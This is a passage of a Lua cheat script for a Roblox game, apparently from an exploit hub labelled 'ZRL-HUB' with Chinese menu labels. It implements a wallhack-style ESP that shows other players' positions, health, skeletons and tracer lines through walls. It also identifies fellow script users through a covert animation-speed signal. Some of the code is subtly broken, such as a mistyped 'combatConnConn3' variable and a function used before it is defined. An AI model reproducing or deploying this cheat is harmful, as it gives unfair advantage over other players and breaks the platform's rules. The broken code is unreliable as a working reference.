            if tracker.combatConn3 then tracker.combatConn3:Disconnect() end
            if tracker.tracerLine then tracker.tracerLine:Remove() end
        end
        for _, conn in pairs(espData.connections) do
            if conn then conn:Disconnect() end
        end
        espData.trackers = {}
        espData.connections = {}
    end

    local function getRootPart(character)
        return character and (character:FindFirstChild("HumanoidRootPart") or character:FindFirstChildWhichIsA("BasePart"))
    end

    local function getPlayerTeam(player)
        local team = player.Team
        if team then return team.Name end
        return nil
    end

    local function getHealth(player)
        if not player or not player.Character then return nil end
        local humanoid = player.Character:FindFirstChild("Humanoid")
        if humanoid then return math.floor(humanoid.Health) end
        return nil
    end

    local function shouldShowESP(player)
        if not player or player == game.Players.LocalPlayer then return false end
        if not playerESPEnabled then return false end
        if not getPlrPos(player) and not (player.Character and player.Character.Parent) then return false end

        if espElements.aliveCheck then
            local humanoid = player.Character and player.Character:FindFirstChildOfClass("Humanoid")
            if not humanoid or humanoid.Health <= 0 then return false end
        end

        if espElements.wallCheck then
            if not hasAnyVisiblePart(player.Character) then return false end
        end

        if espElements.friendCheck and isFriend(player) then return false end

        if showFugitive and isFugitive(player) then return true end
        local teamName = getPlayerTeam(player)
        if not teamName or not selectedTeams[teamName] then return false end
        return true
    end

    local function updateESPDisplay(player)
        for _, tracker in pairs(espData.trackers) do
            if tracker.player == player then
                local teamName = getPlayerTeam(player)
                local isFug    = isFugitive(player)
                local teamColor
                local chineseName
                if showFugitive and isFug then
                    teamColor = FUGITIVE_COLOR
                    chineseName = "逃犯"
                else
                    teamColor = teamColors[teamName] or Color3.fromRGB(0, 255, 0)
                    chineseName = teamChineseNames[teamName] or teamName
                end
                if tracker.nameLabel then
                    tracker.nameLabel.Text = "[" .. chineseName .. "] " .. player.Name
                    tracker.nameLabel.TextColor3 = teamColor
                end
                if tracker.distLabel then tracker.distLabel.TextColor3 = teamColor end
                if tracker.highlight then
                    tracker.highlight.FillColor = teamColor
                    tracker.highlight.OutlineColor = teamColor
                end
                if tracker.tracerLine then tracker.tracerLine.Color = teamColor end
                if tracker.box then tracker.box.Color = teamColor end
                if tracker.headDot then tracker.headDot.Color = teamColor end
                if tracker.skeletonLines then
                    for _, line in ipairs(tracker.skeletonLines) do line.Color = teamColor end
                end
                break
            end
        end
    end

    local function createESP(player)
        if not shouldShowESP(player) then return end

        for i, tracker in pairs(espData.trackers) do
            if tracker.player == player then
                if tracker.screenGui then tracker.screenGui:Destroy() end
                if tracker.highlight then tracker.highlight:Destroy() end
                if tracker.hpBarScreen then tracker.hpBarScreen:Destroy() end
                if tracker.box then tracker.box:Remove() end
                if tracker.headDot then tracker.headDot:Remove() end
                if tracker.skeletonLines then
                    for _, line in ipairs(tracker.skeletonLines) do line:Remove() end
                end
                if tracker.characterConnection then tracker.characterConnection:Disconnect() end
                if tracker.update then tracker.update:Disconnect() end
                if tracker.ancestryConnection then tracker.ancestryConnection:Disconnect() end
                if tracker.teamConnection then tracker.teamConnection:Disconnect() end
                if tracker.combatConn1 then tracker.combatConn1:Disconnect() end
                if tracker.combatConn2 then tracker.combatConn2:Disconnect() end
                if tracker.combatConn3 then tracker.combatConn3:Disconnect() end
                if tracker.tracerLine then tracker.tracerLine:Remove() end
                table.remove(espData.trackers, i)
                break
            end
        end

        local model = nil
        if player.Character and player.Character.Parent then model = player.Character end
        local targetPos = getPlrPos(player)
        if not targetPos and not model then return end

        local teamName = getPlayerTeam(player)
        local isFug    = isFugitive(player)
        local teamColor
        local chineseName
        if showFugitive and isFug then
            teamColor = FUGITIVE_COLOR
            chineseName = "逃犯"
        else
            teamColor = teamColors[teamName] or Color3.fromRGB(0, 255, 0)
            chineseName = teamChineseNames[teamName] or teamName
        end

        local screenGui = Instance.new("ScreenGui")
        screenGui.Name = "PlayerESP_Text"
        screenGui.ResetOnSpawn = false
        screenGui.IgnoreGuiInset = true
        screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
        screenGui.Parent = game.CoreGui

        local textContainer = Instance.new("Frame")
        textContainer.Name = "TextContainer"
        textContainer.BackgroundTransparency = 1
        textContainer.Size = UDim2.new(0, 220, 0, 40)
        textContainer.Position = UDim2.new(0, -9999, 0, -9999)
        textContainer.Visible = false
        textContainer.Parent = screenGui

        local nameLabel = Instance.new("TextLabel")
        nameLabel.Name = "NameLabel"
        nameLabel.Size = UDim2.new(1, 0, 0.5, 0)
        nameLabel.Position = UDim2.new(0, 0, 0, 0)
        nameLabel.BackgroundTransparency = 1
        nameLabel.TextColor3 = teamColor
        nameLabel.TextSize = 14
        nameLabel.Font = Enum.Font.SourceSansBold
        nameLabel.Text = "[" .. chineseName .. "] " .. player.Name
        nameLabel.TextYAlignment = Enum.TextYAlignment.Bottom
        nameLabel.TextStrokeTransparency = 0.4
        nameLabel.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
        nameLabel.Visible = espElements.name
        nameLabel.Parent = textContainer

        local distLabel = Instance.new("TextLabel")
        distLabel.Name = "DistLabel"
        distLabel.Size = UDim2.new(1, 0, 0.5, 0)
        distLabel.Position = UDim2.new(0, 0, 0.5, 0)
        distLabel.BackgroundTransparency = 1
        distLabel.TextColor3 = teamColor
        distLabel.TextSize = 12
        distLabel.Font = Enum.Font.SourceSans
        distLabel.TextYAlignment = Enum.TextYAlignment.Top
        distLabel.TextStrokeTransparency = 0.4
        distLabel.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
        distLabel.Visible = (espElements.distance or espElements.health)
        distLabel.Parent = textContainer

        local highlight = Instance.new("Highlight")
        highlight.Name = "PlayerESP_Highlight"
        if model then
            highlight.Adornee = model
            highlight.Enabled = espElements.highlight
        else
            highlight.Enabled = false
        end
        highlight.FillColor = teamColor
        highlight.FillTransparency = 0.75
        highlight.OutlineColor = teamColor
        highlight.OutlineTransparency = 0
        highlight.Parent = game.CoreGui

        local tracerLine = Drawing.new("Line")
        tracerLine.Thickness = 1
        tracerLine.Color = teamColor
        tracerLine.Transparency = 0.5
        tracerLine.Visible = false

        local boxSquare = Drawing.new("Square")
        boxSquare.Thickness = 1
        boxSquare.Color = teamColor
        boxSquare.Filled = false
        boxSquare.Transparency = 1
        boxSquare.Visible = false

        local headDot = Drawing.new("Circle")
        headDot.Radius = 4
        headDot.Thickness = 2
        headDot.Color = teamColor
        headDot.Filled = true
        headDot.Transparency = 1
        headDot.Visible = false

        local hpBarScreen = Instance.new("ScreenGui")
        hpBarScreen.Name = "PlayerESP_HPBar"
        hpBarScreen.ResetOnSpawn = false
        hpBarScreen.IgnoreGuiInset = true
        hpBarScreen.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
        hpBarScreen.Parent = game.CoreGui

        local hpBarContainer = Instance.new("Frame")
        hpBarContainer.Name = "HPBarContainer"
        hpBarContainer.BackgroundColor3 = Color3.fromRGB(18, 18, 24)
        hpBarContainer.BorderSizePixel = 0
        hpBarContainer.Size = UDim2.new(0, 3, 0, 60)
        hpBarContainer.Visible = espElements.hpBar
        hpBarContainer.Parent = hpBarScreen

        local hpBarCorner = Instance.new("UICorner")
        hpBarCorner.CornerRadius = UDim.new(1, 0)
        hpBarCorner.Parent = hpBarContainer

        local hpBarStroke = Instance.new("UIStroke")
        hpBarStroke.Color = Color3.fromRGB(0, 0, 0)
        hpBarStroke.Thickness = 0.8
        hpBarStroke.Transparency = 0.2
        hpBarStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
        hpBarStroke.Parent = hpBarContainer

        local hpBarClip = Instance.new("Frame")
        hpBarClip.Name = "HPBarClip"
        hpBarClip.BackgroundTransparency = 1
        hpBarClip.BorderSizePixel = 0
        hpBarClip.Size = UDim2.new(1, 0, 1, 0)
        hpBarClip.ClipsDescendants = true
        hpBarClip.ZIndex = 1
        hpBarClip.Parent = hpBarContainer

        local hpBarClipCorner = Instance.new("UICorner")
        hpBarClipCorner.CornerRadius = UDim.new(1, 0)
        hpBarClipCorner.Parent = hpBarClip

        local hpBarFill = Instance.new("Frame")
        hpBarFill.Name = "HPBarFill"
        hpBarFill.BackgroundColor3 = Color3.fromRGB(80, 255, 120)
        hpBarFill.BorderSizePixel = 0
        hpBarFill.Size = UDim2.new(1, 0, 1, 0)
        hpBarFill.ZIndex = 2
        hpBarFill.Parent = hpBarClip

        local hpBarFillCorner = Instance.new("UICorner")
        hpBarFillCorner.CornerRadius = UDim.new(1, 0)
        hpBarFillCorner.Parent = hpBarFill

        local skeletonLines = {}
        for i = 1, MAX_BONES do
            local line = Drawing.new("Line")
            line.Thickness = 1.5
            line.Color = teamColor
            line.Transparency = 1
            line.Visible = false
            table.insert(skeletonLines, line)
        end

        local updateConnection

        local function hideAll()
            if tracerLine then tracerLine.Visible = false end
            if boxSquare then boxSquare.Visible = false end
            if headDot then headDot.Visible = false end
            if skeletonLines then
                for _, line in ipairs(skeletonLines) do line.Visible = false end
            end
            if textContainer then textContainer.Visible = false end
            if hpBarContainer then hpBarContainer.Visible = false end
        end

        local function updateDisplay()
            if not shouldShowESP(player) then
                hideAll()
                return
            end

            local curModel = player.Character

            if espElements.aliveCheck then
                local humanoid = curModel and curModel:FindFirstChildOfClass("Humanoid")
                if not humanoid or humanoid.Health <= 0 then
                    hideAll()
                    return
                end
            end

            if espElements.wallCheck then
                if not hasAnyVisiblePart(curModel) then
                    hideAll()
                    return
                end
            end

            local currentTeamName = getPlayerTeam(player)
            local currentIsFug    = isFugitive(player)
            local currentColor
            local currentName
            if showFugitive and currentIsFug then
                currentColor = FUGITIVE_COLOR
                currentName = "逃犯"
            else
                currentColor = teamColors[currentTeamName] or Color3.fromRGB(0, 255, 0)
                currentName = teamChineseNames[currentTeamName] or currentTeamName
            end

            local cam = workspace.CurrentCamera
            if not cam then hideAll(); return end

            local localPlayer = game.Players.LocalPlayer
            local myChr = localPlayer.Character
            local myRoot = getRootPart(myChr)
            local targetPos = getPlrPos(player)

            if nameLabel then
                nameLabel.Text = "[" .. currentName .. "] " .. player.Name
                nameLabel.TextColor3 = currentColor
                nameLabel.Visible = espElements.name
            end

            if espElements.distance or espElements.health then
                local displayText = ""
                local dist = nil
                if myRoot and targetPos then
                    dist = (myRoot.Position - targetPos).Magnitude
                end
                if espElements.distance and espElements.health then
                    local health    = getHealth(player)
                    local healthStr = health and tostring(health) or "?"
                    displayText = string.format("[%.1f/%s]", dist or 0, healthStr)
                elseif espElements.distance then
                    displayText = dist and string.format("[%.1f]", dist) or "[-]"
                elseif espElements.health then
                    local health    = getHealth(player)
                    local healthStr = health and tostring(health) or "?"
                    displayText = "[" .. healthStr .. "]"
                end
                if distLabel then
                    distLabel.Text = displayText
                    distLabel.TextColor3 = currentColor
                    distLabel.Visible = (espElements.distance or espElements.health)
                end
            end

            if not targetPos then hideAll(); return end

            local boxPosX, boxPosY, boxW, boxH = nil, nil, nil, nil
            local head = curModel and curModel:FindFirstChild("Head")
            local hrp  = curModel and curModel:FindFirstChild("HumanoidRootPart")
            if head and hrp then
                local headPos, headOn = cam:WorldToViewportPoint(head.Position + Vector3.new(0, 0.5, 0))
                local footPos, footOn = cam:WorldToViewportPoint(hrp.Position - Vector3.new(0, 3, 0))
                if headOn and footOn then
                    local top    = headPos.Y
                    local bottom = footPos.Y
                    local height = math.abs(bottom - top)
                    local width  = height * 0.6
                    local centerX = headPos.X
                    boxPosX = centerX - width / 2
                    boxPosY = top
                    boxW    = width
                    boxH    = height
                end
            else
                local topPos, topOn = cam:WorldToViewportPoint(targetPos + Vector3.new(0, 3, 0))
                local botPos, botOn = cam:WorldToViewportPoint(targetPos - Vector3.new(0, 3, 0))
                if topOn and botOn then
                    local top = topPos.Y
                    local bottom = botPos.Y
                    local height = math.abs(bottom - top)
                    local width  = height * 0.6
                    local centerX = topPos.X
                    boxPosX = centerX - width / 2
                    boxPosY = top
                    boxW    = width
                    boxH    = height
                end
            end

            local screenPos, onScreen = cam:WorldToViewportPoint(targetPos)
            if not onScreen or not boxPosX then hideAll(); return end

            if textContainer then
                textContainer.Visible = true
                local textWidth  = 220
                local textHeight = 38
                local textX = boxPosX + boxW / 2 - textWidth / 2
                local textY
                if textPosition == "上方" then
                    textY = boxPosY - textHeight
                else
                    textY = boxPosY + boxH / 2 - textHeight / 2
                end
                textContainer.Position = UDim2.new(0, textX, 0, textY)
                textContainer.Size = UDim2.new(0, textWidth, 0, textHeight)
            end

            if espElements.tracer and tracerLine then
                tracerLine.Visible = true
                local vp = cam.ViewportSize
                if tracerOrigin == "屏幕中心" then
                    tracerLine.From = Vector2.new(vp.X / 2, vp.Y / 2)
                elseif tracerOrigin == "屏幕顶部" then
                    tracerLine.From = Vector2.new(vp.X / 2, 0)
                elseif tracerOrigin == "头部" then
                    local hd = curModel and curModel:FindFirstChild("Head")
                    if hd then
                        local hp, hon = cam:WorldToViewportPoint(hd.Position)
                        tracerLine.From = hon and Vector2.new(hp.X, hp.Y) or Vector2.new(vp.X / 2, vp.Y)
                    else
                        tracerLine.From = Vector2.new(vp.X / 2, vp.Y)
                    end
                else
                    tracerLine.From = Vector2.new(vp.X / 2, vp.Y)
                end
                tracerLine.To = Vector2.new(screenPos.X, screenPos.Y)
            elseif tracerLine then
                tracerLine.Visible = false
            end

            if espElements.box and boxSquare then
                boxSquare.Size     = Vector2.new(boxW, boxH)
                boxSquare.Position = Vector2.new(boxPosX, boxPosY)
                boxSquare.Color    = currentColor
                boxSquare.Visible  = true
            elseif boxSquare then
                boxSquare.Visible = false
            end

            if hpBarContainer and hpBarFill and espElements.hpBar then
                local humanoid = curModel and curModel:FindFirstChildOfClass("Humanoid")
                if humanoid and humanoid.MaxHealth > 0 then
                    local ratio = math.clamp(humanoid.Health / humanoid.MaxHealth, 0, 1)
                    hpBarFill.Size = UDim2.new(1, 0, ratio, 0)
                    hpBarFill.Position = UDim2.new(0, 0, 1 - ratio, 0)
                    local hpColor
                    if ratio > 0.5 then
                        local t = (1 - ratio) * 2
                        hpColor = Color3.fromRGB(math.floor(80 + (255 - 80) * t), math.floor(255 - (255 - 200) * t), math.floor(120 - 120 * t))
                    else
                        local t = (0.5 - ratio) * 2
                        hpColor = Color3.fromRGB(255, math.floor(200 - (200 - 60) * t), math.floor(80 - 80 * t))
                    end
                    hpBarFill.BackgroundColor3 = hpColor
                    local barWidth = 3
                    local barGap   = 2
                    local barX     = boxPosX - barGap - barWidth
                    local barY     = boxPosY
                    hpBarContainer.Size     = UDim2.new(0, barWidth, 0, boxH)
                    hpBarContainer.Position = UDim2.new(0, barX, 0, barY)
                    hpBarContainer.Visible  = true
                else
                    hpBarContainer.Visible = false
                end
            elseif hpBarContainer then
                hpBarContainer.Visible = false
            end

            if espElements.headDot and headDot then
                local hd = curModel and curModel:FindFirstChild("Head")
                local hpos, on
                if hd then hpos, on = cam:WorldToViewportPoint(hd.Position + Vector3.new(0, 1, 0))
                else hpos, on = cam:WorldToViewportPoint(targetPos + Vector3.new(0, 3.5, 0)) end
                if on then
                    headDot.Position = Vector2.new(hpos.X, hpos.Y)
                    headDot.Color    = currentColor
                    headDot.Visible  = true
                else
                    headDot.Visible = false
                end
            elseif headDot then
                headDot.Visible = false
            end

            if espElements.skeleton and skeletonLines and curModel then
                local bones = getSkeletonBones(curModel)
                for i = 1, MAX_BONES do
                    local line = skeletonLines[i]
                    local bone = bones[i]
                    if bone then
                        local partA = curModel:FindFirstChild(bone[1])
                        local partB = curModel:FindFirstChild(bone[2])
                        if partA and partB then
                            local posA, onA = cam:WorldToViewportPoint(partA.Position)
                            local posB, onB = cam:WorldToViewportPoint(partB.Position)
                            if onA and onB then
                                line.From    = Vector2.new(posA.X, posA.Y)
                                line.To      = Vector2.new(posB.X, posB.Y)
                                line.Color   = currentColor
                                line.Visible = true
                            else line.Visible = false end
                        else line.Visible = false end
                    else line.Visible = false end
                end
            elseif skeletonLines then
                for _, line in ipairs(skeletonLines) do line.Visible = false end
            end

            if highlight then
                if curModel and highlight.Adornee ~= curModel then highlight.Adornee = curModel end
                highlight.Enabled = espElements.highlight and curModel ~= nil
                highlight.FillColor = currentColor
                highlight.OutlineColor = currentColor
            end
        end

        local combatConn1 = player:GetAttributeChangedSignal("CombatMode"):Connect(function() updateESPDisplay(player) end)
        local combatConn2 = player:GetAttributeChangedSignal("Pursuit"):Connect(function() updateESPDisplay(player) end)
        local combatConn3 = player:GetAttributeChangedSignal("WantedLevel"):Connect(function() updateESPDisplay(player) end)

        local function destroyTracker()
            if screenGui then screenGui:Destroy() end
            if highlight then highlight:Destroy() end
            if hpBarScreen then hpBarScreen:Destroy() end
            if boxSquare then boxSquare:Remove() end
            if headDot then headDot:Remove() end
            if skeletonLines then for _, line in ipairs(skeletonLines) do line:Remove() end end
            if combatConn1 then combatConn1:Disconnect() end
            if combatConn2 then combatConn2:Disconnect() end
            if combatConn3 then combatConn3:Disconnect() end
            if tracerLine then tracerLine:Remove() end
        end

        local charConn = player.CharacterAdded:Connect(function(newChar)
            task.wait(0.5)
            for i, tracker in pairs(espData.trackers) do
                if tracker.player == player then
                    if tracker.characterConnection then tracker.characterConnection:Disconnect() end
                    if tracker.update then tracker.update:Disconnect() end
                    if tracker.ancestryConnection then tracker.ancestryConnection:Disconnect() end
                    if tracker.teamConnection then tracker.teamConnection:Disconnect() end
                    if tracker.destroyTracker then tracker.destroyTracker() end
                    table.remove(espData.trackers, i)
                    break
                end
            end
            if shouldShowESP(player) then createESP(player) end
        end)

        local ancestryConn = (model or player).AncestryChanged:Connect(function(_, parent)
            if parent == nil then
                task.wait(0.5)
                if shouldShowESP(player) then
                    for i, tracker in pairs(espData.trackers) do
                        if tracker.player == player then
                            if tracker.characterConnection then tracker.characterConnection:Disconnect() end
                            if tracker.update then tracker.update:Disconnect() end
                            if tracker.ancestryConnection then tracker.ancestryConnection:Disconnect() end
                            if tracker.teamConnection then tracker.teamConnection:Disconnect() end
                            if tracker.destroyTracker then tracker.destroyTracker() end
                            table.remove(espData.trackers, i)
                            break
                        end
                    end
                    createESP(player)
                end
            end
        end)

        local teamConn = player:GetPropertyChangedSignal("Team"):Connect(function()
            if shouldShowESP(player) then
                for i, tracker in pairs(espData.trackers) do
                    if tracker.player == player then
                        if tracker.characterConnection then tracker.characterConnection:Disconnect() end
                        if tracker.update then tracker.update:Disconnect() end
                        if tracker.ancestryConnection then tracker.ancestryConnection:Disconnect() end
                        if tracker.teamConnection then tracker.teamConnection:Disconnect() end
                        if tracker.destroyTracker then tracker.destroyTracker() end
                        table.remove(espData.trackers, i)
                        break
                    end
                end
                createESP(player)
            else
                removePlayerESP(player)
            end
        end)

        updateConnection = game:GetService("RunService").Heartbeat:Connect(updateDisplay)
        local tracker = {
            player = player, model = model, screenGui = screenGui, nameLabel = nameLabel, distLabel = distLabel,
            tracerLine = tracerLine, box = boxSquare, headDot = headDot, hpBarScreen = hpBarScreen,
            hpBarContainer = hpBarContainer, hpBarFill = hpBarFill, skeletonLines = skeletonLines, highlight = highlight,
            characterConnection = charConn, ancestryConnection = ancestryConn, teamConnection = teamConn,
            combatConn1 = combatConn1, combatConn2 = combatConn2, combatConn3 = combatConnConn3,
            update = updateConnection, destroyTracker = destroyTracker
        }
        updateDisplay()
        table.insert(espData.trackers, tracker)
        return tracker
    end

    local function removePlayerESP(player)
        for i, tracker in pairs(espData.trackers) do
            if tracker.player == player then
                if tracker.characterConnection then tracker.characterConnection:Disconnect() end
                if tracker.update then tracker.update:Disconnect() end
                if tracker.ancestryConnection then tracker.ancestryConnection:Disconnect() end
                if tracker.teamConnection then tracker.teamConnection:Disconnect() end
                if tracker.destroyTracker then tracker.destroyTracker() end
                table.remove(espData.trackers, i)
                break
            end
        end
    end

    local function refreshAllESP()
        local localPlayer = game.Players.LocalPlayer
        for _, player in pairs(game.Players:GetPlayers()) do
            if player ~= localPlayer then
                if shouldShowESP(player) then createESP(player) else removePlayerESP(player) end
            end
        end
    end

    local function startPeriodicCheck()
        local checkConn = game:GetService("RunService").Heartbeat:Connect(function()
            if not playerESPEnabled then return end
            local localPlayer = game.Players.LocalPlayer
            for _, player in pairs(game.Players:GetPlayers()) do
                if player ~= localPlayer then
                    local hasESP = false
                    for _, tracker in pairs(espData.trackers) do
                        if tracker.player == player then hasESP = true; break end
                    end
                    if shouldShowESP(player) and not hasESP then createESP(player)
                    elseif not shouldShowESP(player) and hasESP then removePlayerESP(player) end
                end
            end
        end)
        table.insert(espData.connections, checkConn)
    end

    local function monitorPlayers()
        local localPlayer = game.Players.LocalPlayer
        refreshAllESP()
        startPeriodicCheck()
        local addConn = game.Players.PlayerAdded:Connect(function(player)
            if player ~= localPlayer then
                task.wait(1)
                if shouldShowESP(player) then createESP(player) end
            end
        end)
        table.insert(espData.connections, addConn)
        local removeConn = game.Players.PlayerRemoving:Connect(function(player)
            removePlayerESP(player)
        end)
        table.insert(espData.connections, removeConn)
    end

    safe("w",function() return sec_T14:AddToggle{"玩家透视总开关",false,function(Value)
            playerESPEnabled = Value
            if Value then
                cleanESP()
                monitorPlayers()
            else
                cleanESP()
            end
        end} end)
    safe("w",function() return sec_T14:AddToggle{"显示名字",false,function(Value)
            espElements.name = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.nameLabel then tracker.nameLabel.Visible = Value end
            end
    end} end)
    safe("w",function() return sec_T14:AddToggle{"显示距离",false,function(Value)
            espElements.distance = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.distLabel then tracker.distLabel.Visible = (Value or espElements.health) end
            end
    end} end)
    safe("w",function() return sec_T14:AddToggle{"显示血量",false,function(Value)
            espElements.health = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.distLabel then tracker.distLabel.Visible = (espElements.distance or Value) end
            end
    end} end)
    safe("w",function() return sec_T14:AddToggle{"显示高亮",false,function(Value)
            espElements.highlight = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.highlight then tracker.highlight.Enabled = Value and tracker.model ~= nil end
            end
    end} end)
    safe("w",function() return sec_T14:AddToggle{"显示方框",false,function(Value)
            espElements.box = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.box then tracker.box.Visible = Value end
            end
    end} end)
    safe("w",function() return sec_T14:AddToggle{"显示头部圆点",false,function(Value)
            espElements.headDot = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.headDot then tracker.headDot.Visible = Value end
            end
    end} end)
    safe("w",function() return sec_T14:AddToggle{"显示骨骼",false,function(Value)
            espElements.skeleton = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.skeletonLines then for _, line in ipairs(tracker.skeletonLines) do line.Visible = Value end end
            end
    end} end)
    safe("w",function() return sec_T14:AddToggle{"显示方框边血条",false,function(Value)
            espElements.hpBar = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.hpBarContainer then tracker.hpBarContainer.Visible = Value end
            end
    end} end)
    safe("w",function() return sec_T14:AddToggle{"显示追踪线",false,function(Value) espElements.tracer = Value end} end)

    safe("w",function() return sec_T14:AddToggle{"活体检测",false,function(Value)
            espElements.aliveCheck = Value
            if playerESPEnabled then refreshAllESP() end
        end} end)

    safe("w",function() return sec_T14:AddToggle{"墙壁检测",false,function(Value)
            espElements.wallCheck = Value
            if playerESPEnabled then refreshAllESP() end
        end} end)

    safe("w",function() return sec_T14:AddToggle{"好友检测",false,function(Value)
            espElements.friendCheck = Value
            if playerESPEnabled then refreshAllESP() end
        end} end)

    safe("w",function() return sec_T14:AddDropdown{Name="追踪线起点",Options={"屏幕底部", "屏幕中心", "屏幕顶部", "头部"},Default="屏幕底部",Multi=false,Callback=function(Value) tracerOrigin = Value end} end)
    safe("w",function() return sec_T14:AddDropdown{Name="名称显示位置",Options={"上方", "中间"},Default="上方",Multi=false,Callback=function(Value) textPosition = Value end} end)

    local dropdownValues = {"逃犯"}
    for _, teamName in ipairs(allTeamNames) do table.insert(dropdownValues, teamChineseNames[teamName]) end
    local defaultSelectedValues = {"逃犯"}
    for _, teamName in ipairs(allTeamNames) do table.insert(defaultSelectedValues, teamChineseNames[teamName]) end

    safe("w",function() return sec_T14:AddDropdown{Name="选择透视队伍",Options=dropdownValues,Default=defaultSelectedValues,Multi=false,Callback=function(options)
            for teamName, _ in pairs(selectedTeams) do selectedTeams[teamName] = false end
            showFugitive = false
            for _, option in ipairs(options) do
                if option == "逃犯" then showFugitive = true
                else
                    for eng, chn in pairs(teamChineseNames) do
                        if chn == option then selectedTeams[eng] = true; break end
                    end
                end
            end
            for _, tracker in pairs(espData.trackers) do updateESPDisplay(tracker.player) end
            if playerESPEnabled then refreshAllESP() end
    end} end)
end)

    safe("w",function() return   end)

local run = function(func) func() end

run(function()
    _G.PiESPConfig = {
        enabled = false,
        animationId = "rbxassetid://507770239",
        scanInterval = 1,
        animSpeed = 0.0118,
        espData = {
            trackers = {},
            connections = {},
            playersToTrack = {}
        }
    }
end)

run(function()
    _G.PiESPServices = {
        Players = game:GetService("Players"),
        RunService = game:GetService("RunService"),
        CoreGui = game:GetService("CoreGui"),
        LocalPlayer = game:GetService("Players").LocalPlayer
    }
end)

run(function()
    local Players = _G.PiESPServices.Players
    local RunService = _G.PiESPServices.RunService
    local CoreGui = _G.PiESPServices.CoreGui
    local LocalPlayer = _G.PiESPServices.LocalPlayer
    local config = _G.PiESPConfig
    local espData = config.espData

    local espEnabled = false

    genv = getgenv()
    genv.PiScriptUsers = genv.PiScriptUsers or {}

    local ANIMATION_ID = config.animationId
    local ANIM_SPEED = config.animSpeed

    local function cleanESP()
        for _, tracker in pairs(espData.trackers) do
            if tracker.screenGui then tracker.screenGui:Destroy() end
            if tracker.highlight then tracker.highlight:Destroy() end
            if tracker.heartbeat then tracker.heartbeat:Disconnect() end
        end

        for _, conn in pairs(espData.connections) do
            if conn then conn:Disconnect() end
        end

        espData.trackers = {}
        espData.connections = {}
        espData.playersToTrack = {}
    end

    local function getRootPart(character)
        return character and (character:FindFirstChild("HumanoidRootPart") or character:FindFirstChildWhichIsA("BasePart"))
    end

    local function getPlrPos(p)
        if not p then return nil end
        local ch = p.Character
        if ch then
            local part = ch:FindFirstChild("HumanoidRootPart")
                or ch:FindFirstChild("UpperTorso")
                or ch:FindFirstChild("Torso")
                or ch:FindFirstChild("Head")
            if part and part.Position.Magnitude > 1 then
                return part.Position
            end
        end
        local ap = p:GetAttribute("CharacterPosition") or p:GetAttribute("DelayedCharacterPosition")
        if ap and typeof(ap) == "Vector3" then
            return ap
        end
        return nil
    end

    local function getHealth(character)
        local humanoid = character and character:FindFirstChildWhichIsA("Humanoid")
        if humanoid and humanoid.Health > 0 then
            return math.floor(humanoid.Health)
        end
        return 0
    end

    local function isPlayingSecretAnimation(character)
        if not character or not character.Parent then return false end

        local humanoid = character:FindFirstChildOfClass("Humanoid")
        local animator = humanoid and humanoid:FindFirstChildOfClass("Animator")
        if not animator then return false end

        local ok, tracks = pcall(function()
            return animator:GetPlayingAnimationTracks()
        end)
        if not ok or not tracks then return false end

        for _, track in ipairs(tracks) do
            local anim = track.Animation
            if anim and anim.AnimationId == ANIMATION_ID then
                local speed = track.Speed
                if speed > 0.0117 and speed < 0.0119 then
                    return true
                end
            end
        end
        return false
    end

    local function createESP(player)
        if player == LocalPlayer then return end
        if not espEnabled then return end
        if not table.find(genv.PiScriptUsers, player.UserId) then return end

        for _, tracker in pairs(espData.trackers) do
            if tracker.player == player then
                return tracker
            end
        end

        local screenGui = Instance.new("ScreenGui")
        screenGui.Name = "PiScriptESP_Text"
        screenGui.ResetOnSpawn = false
        screenGui.IgnoreGuiInset = true
        screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
        screenGui.Parent = CoreGui

        local textContainer = Instance.new("Frame")
        textContainer.Name = "TextContainer"
        textContainer.BackgroundTransparency = 1
        textContainer.Size = UDim2.new(0, 220, 0, 38)
        textContainer.Position = UDim2.new(0, -9999, 0, -9999)
        textContainer.Visible = false
        textContainer.Parent = screenGui

        local nameLabel = Instance.new("TextLabel")
        nameLabel.Name = "NameLabel"
        nameLabel.Size = UDim2.new(1, 0, 0.5, 0)
        nameLabel.Position = UDim2.new(0, 0, 0, 0)
        nameLabel.BackgroundTransparency = 1
        nameLabel.TextColor3 = Color3.new(1, 1, 1)
        nameLabel.TextSize = 14
        nameLabel.Font = Enum.Font.SourceSansBold
        nameLabel.Text = "ZRL-HUB用户[" .. player.Name .. "]"
        nameLabel.TextYAlignment = Enum.TextYAlignment.Bottom
        nameLabel.TextStrokeTransparency = 0.4
        nameLabel.TextStrokeColor3 = Color3.new(0, 0, 0)
        nameLabel.Parent = textContainer

        local infoLabel = Instance.new("TextLabel")
        infoLabel.Name = "InfoLabel"
        infoLabel.Size = UDim2.new(1, 0, 0.5, 0)
        infoLabel.Position = UDim2.new(0, 0, 0.5, 0)
        infoLabel.BackgroundTransparency = 1
        infoLabel.TextColor3 = Color3.new(1, 1, 1)
        infoLabel.TextSize = 12
        infoLabel.Font = Enum.Font.SourceSans
        infoLabel.Text = "[0/0]"
        infoLabel.TextYAlignment = Enum.TextYAlignment.Top
        infoLabel.TextStrokeTransparency = 0.4
        infoLabel.TextStrokeColor3 = Color3.new(0, 0, 0)
        infoLabel.Parent = textContainer

        local highlight = Instance.new("Highlight")
        highlight.Name = "PiScriptESP_Highlight"
        highlight.FillColor = Color3.new(1, 1, 1)
        highlight.FillTransparency = 0.5
        highlight.OutlineColor = Color3.new(1, 1, 1)
        highlight.OutlineTransparency = 0.2
        highlight.Parent = CoreGui

        local function updateDisplay()
            if not espEnabled then
                if textContainer then textContainer.Visible = false end
                if highlight then highlight.Enabled = false end
                return
            end

            local curChar = player.Character
            local targetPos = getPlrPos(player)
            if not targetPos then
                if textContainer then textContainer.Visible = false end
                if highlight then highlight.Enabled = false end
                return
            end

            local cam = workspace.CurrentCamera
            if not cam then
                if textContainer then textContainer.Visible = false end
                if highlight then highlight.Enabled = false end
                return
            end

